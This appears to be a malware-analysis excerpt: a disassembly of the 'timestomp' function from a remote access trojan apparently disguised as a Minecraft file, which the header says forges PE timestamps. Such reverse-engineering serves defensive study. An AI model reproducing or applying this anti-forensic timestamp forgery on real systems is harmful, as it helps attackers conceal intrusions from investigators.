; ============================================================
; FUNCTION: main.timestomp
; PURPOSE:  rewrites a file's PE timestamp to a fake date
; SOURCE:   minecraft.DONOTRUN (agent77/DIDY RAT)
; ADDR:     0x140590160 - 0x140590400
; NOTE:     disassembly excerpt for ANALYSIS ONLY.
;           this is NOT a runnable program. do not run it.
; ============================================================

Disassembly of section .text:

0000000140590160 <.text+0x58f160>:
   140590160:	4c 8d 64 24 d0       	lea    -0x30(%rsp),%r12
   140590165:	4d 3b 66 10          	cmp    0x10(%r14),%r12
   140590169:	0f 86 4d 02 00 00    	jbe    0x1405903bc
   14059016f:	55                   	push   %rbp
   140590170:	48 89 e5             	mov    %rsp,%rbp
   140590173:	48 81 ec a8 00 00 00 	sub    $0xa8,%rsp
   14059017a:	48 89 84 24 b8 00 00 	mov    %rax,0xb8(%rsp)
   140590181:	00 
   140590182:	48 89 8c 24 c8 00 00 	mov    %rcx,0xc8(%rsp)
   140590189:	00 
   14059018a:	48 85 db             	test   %rbx,%rbx
   14059018d:	0f 84 d8 01 00 00    	je     0x14059036b
   140590193:	48 85 ff             	test   %rdi,%rdi
   140590196:	0f 85 ea 00 00 00    	jne    0x140590286
   14059019c:	48 89 9c 24 c0 00 00 	mov    %rbx,0xc0(%rsp)
   1405901a3:	00 
   1405901a4:	48 89 84 24 b8 00 00 	mov    %rax,0xb8(%rsp)
   1405901ab:	00 
   1405901ac:	48 c7 44 24 68 00 2f 	movq   $0xd2f00,0x68(%rsp)
   1405901b3:	0d 00 
   1405901b5:	c6 84 24 88 00 00 00 	movb   $0x0,0x88(%rsp)
   1405901bc:	00 
   1405901bd:	48 c7 84 24 98 00 00 	movq   $0x1,0x98(%rsp)
   1405901c4:	00 01 00 00 00 
   1405901c9:	48 c7 84 24 a0 00 00 	movq   $0x1,0xa0(%rsp)
   1405901d0:	00 01 00 00 00 
   1405901d5:	48 8d 54 24 68       	lea    0x68(%rsp),%rdx
   1405901da:	48 89 94 24 90 00 00 	mov    %rdx,0x90(%rsp)
   1405901e1:	00 
   1405901e2:	48 8b 05 27 c3 63 00 	mov    0x63c327(%rip),%rax        # 0x140bcc510
   1405901e9:	48 8b 1d 28 c3 63 00 	mov    0x63c328(%rip),%rbx        # 0x140bcc518
   1405901f0:	48 8d 8c 24 88 00 00 	lea    0x88(%rsp),%rcx
   1405901f7:	00 
   1405901f8:	e8 c3 63 c0 ff       	call   0x1401965c0
   1405901fd:	48 89 44 24 78       	mov    %rax,0x78(%rsp)
   140590202:	e8 19 9c b4 ff       	call   0x1400d9e20
   140590207:	90                   	nop
   140590208:	90                   	nop
   140590209:	48 0f ba e0 3f       	bt     $0x3f,%rax
   14059020e:	73 16                	jae    0x140590226
   140590210:	48 8d 14 00          	lea    (%rax,%rax,1),%rdx
   140590214:	48 c1 ea 1f          	shr    $0x1f,%rdx
   140590218:	49 b8 80 7f b1 d7 0d 	movabs $0xdd7b17f80,%r8
   14059021f:	00 00 00 
   140590222:	4a 8d 1c 02          	lea    (%rdx,%r8,1),%rbx
   140590226:	48 8b 54 24 78       	mov    0x78(%rsp),%rdx
   14059022b:	48 83 7a 10 00       	cmpq   $0x0,0x10(%rdx)
   140590230:	75 05                	jne    0x140590237
   140590232:	45 31 c0             	xor    %r8d,%r8d
   140590235:	eb 07                	jmp    0x14059023e
   140590237:	4c 8b 42 08          	mov    0x8(%rdx),%r8
   14059023b:	4d 8b 00             	mov    (%r8),%r8
   14059023e:	4d 89 c1             	mov    %r8,%r9
   140590241:	49 f7 d8             	neg    %r8
   140590244:	48 8b 0d fd 6a 61 00 	mov    0x616afd(%rip),%rcx        # 0x140ba6d48
   14059024b:	90                   	nop
   14059024c:	80 3a 00             	cmpb   $0x0,(%rdx)
   14059024f:	4d 0f 45 c8          	cmovne %r8,%r9
   140590253:	4c 29 cb             	sub    %r9,%rbx
   140590256:	48 81 c3 80 ae fe ff 	add    $0xfffffffffffeae80,%rbx
   14059025d:	31 c0                	xor    %eax,%eax
   14059025f:	48 8d 3d df ca 13 00 	lea    0x13cadf(%rip),%rdi        # 0x1406ccd45
   140590266:	be 13 00 00 00       	mov    $0x13,%esi
   14059026b:	e8 b0 8e b3 ff       	call   0x1400c9120
   140590270:	48 89 df             	mov    %rbx,%rdi
   140590273:	48 89 c1             	mov    %rax,%rcx
   140590276:	48 8b 84 24 b8 00 00 	mov    0xb8(%rsp),%rax
   14059027d:	00 
   14059027e:	48 8b 9c 24 c0 00 00 	mov    0xc0(%rsp),%rbx
   140590285:	00 
   140590286:	48 89 7c 24 60       	mov    %rdi,0x60(%rsp)
   14059028b:	48 89 8c 24 80 00 00 	mov    %rcx,0x80(%rsp)
   140590292:	00 
   140590293:	48 8d 0d 46 0b 17 00 	lea    0x170b46(%rip),%rcx        # 0x140700de0
   14059029a:	bf 01 00 00 00       	mov    $0x1,%edi
   14059029f:	48 8d 35 da 10 13 00 	lea    0x1310da(%rip),%rsi        # 0x1406c1380
   1405902a6:	41 b8 02 00 00 00    	mov    $0x2,%r8d
   1405902ac:	49 c7 c1 ff ff ff ff 	mov    $0xffffffffffffffff,%r9
   1405902b3:	e8 48 d2 b7 ff       	call   0x14010d500
   1405902b8:	48 89 44 24 70       	mov    %rax,0x70(%rsp)
   1405902bd:	48 89 5c 24 58       	mov    %rbx,0x58(%rsp)
   1405902c2:	48 8d 15 0f 11 13 00 	lea    0x13110f(%rip),%rdx        # 0x1406c13d8
   1405902c9:	48 89 14 24          	mov    %rdx,(%rsp)
   1405902cd:	48 c7 44 24 08 02 00 	movq   $0x2,0x8(%rsp)
   1405902d4:	00 00 
   1405902d6:	b9 2b 00 00 00       	mov    $0x2b,%ecx
   1405902db:	48 89 c7             	mov    %rax,%rdi
   1405902de:	48 89 de             	mov    %rbx,%rsi
   1405902e1:	4c 8d 05 c0 dd 13 00 	lea    0x13ddc0(%rip),%r8        # 0x1406ce0a8
   1405902e8:	41 b9 14 00 00 00    	mov    $0x14,%r9d
   1405902ee:	4c 8b 94 24 80 00 00 	mov    0x80(%rsp),%r10
   1405902f5:	00 
   1405902f6:	4c 8b 5c 24 60       	mov    0x60(%rsp),%r11
   1405902fb:	31 c0                	xor    %eax,%eax
   1405902fd:	48 8d 1d 9e f4 14 00 	lea    0x14f49e(%rip),%rbx        # 0x1406df7a2
   140590304:	e8 d7 69 ad ff       	call   0x140066ce0
   140590309:	e8 d2 6c f4 ff       	call   0x1404d6fe0
   14059030e:	48 8d 15 c3 10 13 00 	lea    0x1310c3(%rip),%rdx        # 0x1406c13d8
   140590315:	48 89 14 24          	mov    %rdx,(%rsp)
   140590319:	48 c7 44 24 08 02 00 	movq   $0x2,0x8(%rsp)
   140590320:	00 00 
   140590322:	31 c0                	xor    %eax,%eax
   140590324:	48 8d 1d 77 f4 14 00 	lea    0x14f477(%rip),%rbx        # 0x1406df7a2
   14059032b:	b9 2b 00 00 00       	mov    $0x2b,%ecx
   140590330:	48 8b 7c 24 70       	mov    0x70(%rsp),%rdi
   140590335:	48 8b 74 24 58       	mov    0x58(%rsp),%rsi
   14059033a:	4c 8d 05 b0 cc 13 00 	lea    0x13ccb0(%rip),%r8        # 0x1406ccff1
   140590341:	41 b9 13 00 00 00    	mov    $0x13,%r9d
   140590347:	4c 8b 94 24 80 00 00 	mov    0x80(%rsp),%r10
   14059034e:	00 
   14059034f:	4c 8b 5c 24 60       	mov    0x60(%rsp),%r11
   140590354:	e8 87 69 ad ff       	call   0x140066ce0
   140590359:	e8 82 6c f4 ff       	call   0x1404d6fe0
   14059035e:	31 c0                	xor    %eax,%eax
   140590360:	31 db                	xor    %ebx,%ebx
   140590362:	48 81 c4 a8 00 00 00 	add    $0xa8,%rsp
   140590369:	5d                   	pop    %rbp
   14059036a:	c3                   	ret
   14059036b:	48 8d 05 bb af 13 00 	lea    0x13afbb(%rip),%rax        # 0x1406cb32d
   140590372:	bb 11 00 00 00       	mov    $0x11,%ebx
   140590377:	31 c9                	xor    %ecx,%ecx
   140590379:	31 ff                	xor    %edi,%edi
   14059037b:	48 89 fe             	mov    %rdi,%rsi
   14059037e:	66 90                	xchg   %ax,%ax
   140590380:	e8 5b 62 b6 ff       	call   0x1400f65e0
   140590385:	48 85 c0             	test   %rax,%rax
   140590388:	75 29                	jne    0x1405903b3
   14059038a:	90                   	nop
   14059038b:	48 8d 05 4e aa 0c 00 	lea    0xcaa4e(%rip),%rax        # 0x14065ade0
   140590392:	e8 89 e6 a8 ff       	call   0x14001ea20
   140590397:	48 c7 40 08 11 00 00 	movq   $0x11,0x8(%rax)
   14059039e:	00 
   14059039f:	48 8d 0d 87 af 13 00 	lea    0x13af87(%rip),%rcx        # 0x1406cb32d
   1405903a6:	48 89 08             	mov    %rcx,(%rax)
   1405903a9:	48 89 c3             	mov    %rax,%rbx
   1405903ac:	48 8d 05 ed 60 17 00 	lea    0x1760ed(%rip),%rax        # 0x1407064a0
   1405903b3:	48 81 c4 a8 00 00 00 	add    $0xa8,%rsp
   1405903ba:	5d                   	pop    %rbp
   1405903bb:	c3                   	ret
   1405903bc:	48 89 44 24 08       	mov    %rax,0x8(%rsp)
   1405903c1:	48 89 5c 24 10       	mov    %rbx,0x10(%rsp)
   1405903c6:	48 89 4c 24 18       	mov    %rcx,0x18(%rsp)
   1405903cb:	48 89 7c 24 20       	mov    %rdi,0x20(%rsp)
   1405903d0:	e8 cb 50 af ff       	call   0x1400854a0
   1405903d5:	48 8b 44 24 08       	mov    0x8(%rsp),%rax
   1405903da:	48 8b 5c 24 10       	mov    0x10(%rsp),%rbx
   1405903df:	48 8b 4c 24 18       	mov    0x18(%rsp),%rcx
   1405903e4:	48 8b 7c 24 20       	mov    0x20(%rsp),%rdi
   1405903e9:	e9 72 fd ff ff       	jmp    0x140590160
   1405903ee:	cc                   	int3
   1405903ef:	cc                   	int3
   1405903f0:	cc                   	int3
   1405903f1:	cc                   	int3
   1405903f2:	cc                   	int3
   1405903f3:	cc                   	int3
   1405903f4:	cc                   	int3
   1405903f5:	cc                   	int3
   1405903f6:	cc                   	int3
   1405903f7:	cc                   	int3
   1405903f8:	cc                   	int3
   1405903f9:	cc                   	int3
   1405903fa:	cc                   	int3
   1405903fb:	cc                   	int3
   1405903fc:	cc                   	int3
   1405903fd:	cc                   	int3
   1405903fe:	cc                   	int3
   1405903ff:	cc                   	int3
